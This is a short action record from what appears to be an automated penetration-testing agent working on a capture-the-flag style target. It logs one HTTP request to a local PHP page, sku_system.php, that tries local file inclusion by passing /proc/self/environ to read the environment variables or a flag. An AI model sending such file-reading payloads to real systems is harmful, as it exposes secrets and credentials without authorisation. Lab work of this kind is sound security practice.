# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察响应是否包含环境变量或flag字符串","directly_call_identifier":"sku_system_lfi_environ_test","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"GET","query-params":"file=/proc/self/environ","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_system.php"},"identifier":"sku_system_lfi_environ_test","next_movements":[{"id":"vuln_exploit","op":"done"}]}
```

